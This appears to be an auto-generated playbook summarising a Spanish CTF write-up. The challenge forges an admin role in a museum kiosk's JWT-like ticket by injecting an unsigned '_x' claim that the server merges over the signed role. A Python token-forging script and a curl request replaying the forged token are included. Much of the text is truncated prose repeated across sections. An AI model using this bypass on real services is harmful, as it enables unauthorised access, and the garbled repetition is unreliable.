# Boleto chueco

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-67B3640D86629627`
> Repository: brunoanc/ahau-ctf-2026-writeups
> Original path: web/boleto_chueco/boleto_chueco.md
> Source: https://github.com/brunoanc/ahau-ctf-2026-writeups/blob/3353491bacd5d51ee07ece74b7aea4c624d7bca8/web/boleto_chueco/boleto_chueco.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `jwt`
**Platform:** Unknown
**Difficulty:** 

## Description

La página contiene un kiosco del Museo AHAU que permite registrar un nombre de visitante y obtener un ticket llamado AHSESS. También muestra un enlace hacia /vault, descrito como el archivo del curador, pero al intentar acceder con un ticket normal el servidor rechaza la solicitud. Al registrar el usuario hola, obtuve el ticket: El formato se parece a un JWT simplificado: Al decodificar el payload de Base64URL obtenemos: Por lo tanto, r corresponde al rol, t a un timestamp y u al usuario. Para modificar el payload sin cambiar la firma, separé las tres partes del ticket, decodifiqué el payload en Base64URL, realicé los cambios y lo volví a codificar manteniendo la firma original. Intenté modi

## Concept

La página contiene un kiosco del Museo AHAU que permite registrar un nombre de visitante y obtener un ticket llamado AHSESS. También muestra un enlace hacia /vault, descrito como el archivo del curador, pero al intentar acceder con un ticket normal el servidor rechaza la solicitud. Al registrar el usuario hola, obtuve el ticket: El formato se parece a un JWT simplificado: Al decodificar el payload de Base64URL obtenemos: Por lo tanto, r corresponde al rol, t a un timestamp y u al usuario. Para modificar el payload sin cambiar la firma, separé las tres partes del ticket, decodifiqué el payload en Base64URL, realicé los cambios y lo volví a codificar manteniendo la firma original. Intenté modi

## Objective

Reproduce the documented solution for Boleto chueco and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Análisis
- Análisis (command 2)
- Análisis (command 3)
- Extracción

## Tools

curl, python

## Phases

### analysis: Análisis

La página contiene un kiosco del Museo AHAU que permite registrar un nombre de visitante y obtener un ticket llamado AHSESS. También muestra un enlace hacia /vault, descrito como el archivo del curador, pero al intentar acceder con un ticket normal el servidor rechaza la solicitud. Al registrar el usuario hola, obtuve el ticket: El formato se parece a un JWT simplificado: Al decodificar el payload de Base64URL obtenemos: Por lo tanto, r corresponde al rol, t a un timestamp y u al usuario. Para m

Documented artifact:
AH1..

**Expected:** AH1.eyJyIjoidXNlciIsInQiOjE3ODgxNTcxNzYsInUiOiJob2xhIn0.PEjxF0YksXdQVm6R8T7L81buUDviGt31MN6ABI2HdI8
...
{"r":"user","t":1788157176,"u":"hola"}
...
{"r":"admin","t":1788157176,"u":"hola"}
...
{"detail":"bad signature","error":"invalid ticket"}

### analysis: Análisis (command 2)

La página contiene un kiosco del Museo AHAU que permite registrar un nombre de visitante y obtener un ticket llamado AHSESS. También muestra un enlace hacia /vault, descrito como el archivo del curador, pero al intentar acceder con un ticket normal el servidor rechaza la solicitud. Al registrar el usuario hola, obtuve el ticket: El formato se parece a un JWT simplificado: Al decodificar el payload de Base64URL obtenemos: Por lo tanto, r corresponde al rol, t a un timestamp y u al usuario. Para m

```javascript
function publicClaims(obj) {
  return Object.fromEntries(
    Object.entries(obj).filter(([k]) => !k.startsWith("_"))
  );
}
```

**Expected:** AH1.eyJyIjoidXNlciIsInQiOjE3ODgxNTcxNzYsInUiOiJob2xhIn0.PEjxF0YksXdQVm6R8T7L81buUDviGt31MN6ABI2HdI8
...
{"r":"user","t":1788157176,"u":"hola"}
...
{"r":"admin","t":1788157176,"u":"hola"}
...
{"detail":"bad signature","error":"invalid ticket"}

### analysis: Análisis (command 3)

La página contiene un kiosco del Museo AHAU que permite registrar un nombre de visitante y obtener un ticket llamado AHSESS. También muestra un enlace hacia /vault, descrito como el archivo del curador, pero al intentar acceder con un ticket normal el servidor rechaza la solicitud. Al registrar el usuario hola, obtuve el ticket: El formato se parece a un JWT simplificado: Al decodificar el payload de Base64URL obtenemos: Por lo tanto, r corresponde al rol, t a un timestamp y u al usuario. Para m

Documented artifact:
{
  "r":"user",
  "t":1788157176,
  "u":"test",
  "_test":"hello"
}

**Expected:** AH1.eyJyIjoidXNlciIsInQiOjE3ODgxNTcxNzYsInUiOiJob2xhIn0.PEjxF0YksXdQVm6R8T7L81buUDviGt31MN6ABI2HdI8
...
{"r":"user","t":1788157176,"u":"hola"}
...
{"r":"admin","t":1788157176,"u":"hola"}
...
{"detail":"bad signature","error":"invalid ticket"}

### analysis: Extracción

Después probé incluir un objeto dentro de un campo privado: Esta vez la respuesta cambió y el servidor procesó la solicitud con el rol admin. Entonces, aunque _x no participaba en la firma, el servidor hacía flattening de sus propiedades con los claims normales. Como resultado, el r de _x sobrescribía el r: "user" que sí estaba firmado. De esta forma podíamos modificar el rol efectivo sin conocer la clave de firma. Para generar el ticket modificado utilicé: Esto me dio el nuevo ticket, AH1.eyJyI

Documented artifact:
{
  "r":"user",
  "t":1788157176,
  "u":"test",
  "_x":{
    "r":"admin"
  }
}

### analysis: Extracción (command 2)

Después probé incluir un objeto dentro de un campo privado: Esta vez la respuesta cambió y el servidor procesó la solicitud con el rol admin. Entonces, aunque _x no participaba en la firma, el servidor hacía flattening de sus propiedades con los claims normales. Como resultado, el r de _x sobrescribía el r: "user" que sí estaba firmado. De esta forma podíamos modificar el rol efectivo sin conocer la clave de firma. Para generar el ticket modificado utilicé: Esto me dio el nuevo ticket, AH1.eyJyI

```python
import base64
import json

token = <REDACTED_SECRET>"

header, payload, signature = token.split(".")

def decode(value):
    return base64.urlsafe_b64decode(
        value + "=" * (-len(value) % 4)
    )

def encode(value):
    return base64.urlsafe_b64encode(value).rstrip(b"=").decode()

claims = json.loads(decode(payload))

claims["_x"] = {
    "r": "admin"
}

payload = encode(
    json.dumps(claims, separators=(",", ":")).encode()
)

print(f"{header}.{payload}.{signature}")
```

### analysis: Extracción (command 3)

Después probé incluir un objeto dentro de un campo privado: Esta vez la respuesta cambió y el servidor procesó la solicitud con el rol admin. Entonces, aunque _x no participaba en la firma, el servidor hacía flattening de sus propiedades con los claims normales. Como resultado, el r de _x sobrescribía el r: "user" que sí estaba firmado. De esta forma podíamos modificar el rol efectivo sin conocer la clave de firma. Para generar el ticket modificado utilicé: Esto me dio el nuevo ticket, AH1.eyJyI

```bash
curl \
  -H 'Authorization: Bearer AH1.eyJyIjoidXNlciIsInQiOjE3ODgxNTcxNzYsInUiOiJob2xhIiwiX3giOnsiciI6ImFkbWluIn19.PEjxF0YksXdQVm6R8T7L81buUDviGt31MN6ABI2HdI8' \
  http://{target_ip}:18080/vault
```

## Source

- Repository: `brunoanc/ahau-ctf-2026-writeups`
- Path: `web/boleto_chueco/boleto_chueco.md`
- Commit: `3353491bacd5d51ee07ece74b7aea4c624d7bca8`
- URL: https://github.com/brunoanc/ahau-ctf-2026-writeups/blob/3353491bacd5d51ee07ece74b7aea4c624d7bca8/web/boleto_chueco/boleto_chueco.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
